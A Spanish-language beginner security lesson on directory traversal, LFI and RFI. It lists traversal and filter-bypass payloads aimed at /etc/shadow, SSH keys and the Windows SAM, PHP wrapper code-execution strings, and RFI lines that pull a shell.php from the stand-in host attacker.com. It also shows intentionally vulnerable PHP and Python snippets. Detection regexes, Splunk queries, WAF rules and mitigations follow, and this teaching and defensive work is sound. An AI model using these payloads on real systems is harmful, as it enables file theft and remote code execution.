---
created: 2025-01-01
type: lesson
module: 05-Tipos-Ataques
lesson: 11
status: not-started
difficulty: beginner
tags:
  - concepto
  - ataques
  - directory-traversal
  - web
---

# Directory Traversal (Path Traversal)

## Resumen

> [!abstract] En una frase
> Directory Traversal es una vulnerabilidad que permite a un atacante acceder a archivos fuera del directorio web usando secuencias como "../" para navegar el sistema de archivos.

---

## Concepto

```
Aplicacion vulnerable:
https://ejemplo.com/view?file=report.pdf

Servido desde:
/var/www/html/files/report.pdf

Ataque:
https://ejemplo.com/view?file=../../../etc/passwd

Servidor lee:
/var/www/html/files/../../../etc/passwd
= /etc/passwd

Atacante obtiene /etc/passwd
```

---

## Payloads Comunes

### Secuencias Basicas

```
../
..%2f
..%252f
..\/
....//
..;/
```

### Archivos Objetivo (Linux)

```
../../../../etc/passwd
../../../../etc/shadow
../../../../etc/hosts
../../../../home/user/.ssh/id_rsa
../../../../var/log/auth.log
../../../../proc/self/environ
```

### Archivos Objetivo (Windows)

```
..\..\..\..\Windows\System32\config\SAM
..\..\..\..\Windows\System32\drivers\etc\hosts
..\..\..\..\inetpub\logs\LogFiles
..\..\..\..\Users\Administrator\Desktop\
..\..\..\..\boot.ini
```

### Bypass de Filtros

```
# Si filtran "../"
....//....//etc/passwd
..%00/etc/passwd
..%0d/etc/passwd
%2e%2e%2f (URL encoded)
%252e%252e%252f (double encoded)

# Si requieren extension
../../../etc/passwd%00.pdf
../../../etc/passwd/.

# Encoding alternativo
..%c0%af (UTF-8 overlong)
..%c1%1c
```

---

## Variantes

### Local File Inclusion (LFI)

```php
// Codigo vulnerable
<?php
  include($_GET['page'] . ".php");
?>

// Ataque
?page=../../../etc/passwd%00
?page=php://filter/convert.base64-encode/resource=config

// Con wrappers PHP
?page=php://input (POST data como codigo)
?page=data://text/plain,<?php system('id');?>
```

### Remote File Inclusion (RFI)

```php
// Si allow_url_include = On
?page=http://attacker.com/shell.php
?page=ftp://attacker.com/shell.php
```

---

## Impacto

```
Lectura de archivos:
✓ Configuracion con credenciales
✓ Codigo fuente
✓ Logs con datos sensibles
✓ Claves SSH
✓ Base de datos SQLite

Con LFI a RCE:
✓ Log poisoning (inyectar PHP en logs)
✓ Session file inclusion
✓ /proc/self/environ injection
✓ Wrappers PHP maliciosos
```

---

## Deteccion

### En Logs

```
Patrones sospechosos:
- ../
- ..\
- %2e%2e
- %252e
- /etc/passwd
- /etc/shadow
- boot.ini
- win.ini
```

### Regex

```regex
# Secuencias de traversal
(\.\.\/|\.\.\\|%2e%2e%2f|%252e)

# Archivos sensibles
(etc\/passwd|etc\/shadow|boot\.ini|win\.ini)

# PHP wrappers
(php:\/\/|data:\/\/|expect:\/\/)
```

### SIEM Query

```
# Splunk
index=web sourcetype=access_log
| regex uri="(\.\./|\.\.\\|%2e%2e)"
| stats count by src_ip, uri

# Buscar acceso a archivos sensibles
index=web sourcetype=access_log
| regex uri="(?i)(etc/passwd|etc/shadow|boot\.ini)"
| table _time, src_ip, uri
```

### WAF Rules

```
ModSecurity CRS:
- Rule 930100: Path Traversal Attack
- Rule 930110: Windows Path Traversal
- Rule 930120: OS File Access
```

---

## Mitigacion

### Validacion de Input

```python
# Malo
filename = request.args.get('file')
return send_file('/uploads/' + filename)

# Mejor - whitelist
allowed = ['report.pdf', 'invoice.pdf']
if filename not in allowed:
    abort(403)

# O validar caracteres
import re
if not re.match(r'^[a-zA-Z0-9_-]+\.[a-z]+$', filename):
    abort(400)
```

### Canonicalizacion

```python
import os

base_path = '/var/www/uploads/'
user_input = request.args.get('file')

# Resolver path completo
full_path = os.path.realpath(os.path.join(base_path, user_input))

# Verificar que sigue dentro del directorio permitido
if not full_path.startswith(base_path):
    abort(403)

return send_file(full_path)
```

### Chroot/Sandboxing

```
Ejecutar aplicacion en ambiente restringido
donde "/" es un directorio especifico

Aunque haga ../../../
no puede salir del chroot
```

### Permisos de Sistema

```
Usuario de web server con minimos permisos:
- No puede leer /etc/shadow
- No puede acceder a otros homes
- Solo acceso a directorio web
```

---

## Relevancia SOC

### Alertas

```
Configurar alertas para:
- Secuencias ../ en URLs
- Intentos de acceso a archivos sensibles
- Errores de "file not found" con paths sospechosos
- WAF blocks por path traversal
```

### Investigacion

```
1. Identificar que archivos fueron accedidos
   - Revisar logs de acceso
   - Status codes (200 = exito)

2. Evaluar impacto
   - Archivos con credenciales?
   - Codigo fuente expuesto?
   - Escalaron a RCE?

3. Contener
   - Parchar vulnerabilidad
   - Rotar credenciales expuestas
   - Buscar indicadores de compromiso adicional

4. Timeline
   - Desde cuando explotaban?
   - Que mas hicieron?
```

### MITRE ATT&CK

```
T1083 - File and Directory Discovery
T1005 - Data from Local System

Si escala a RCE:
T1059 - Command and Scripting Interpreter
```

---

## Preguntas de Repaso

1. **Que es directory traversal y como funciona?**
2. **Cual es la diferencia entre LFI y RFI?**
3. **Como se puede escalar LFI a ejecucion de codigo?**

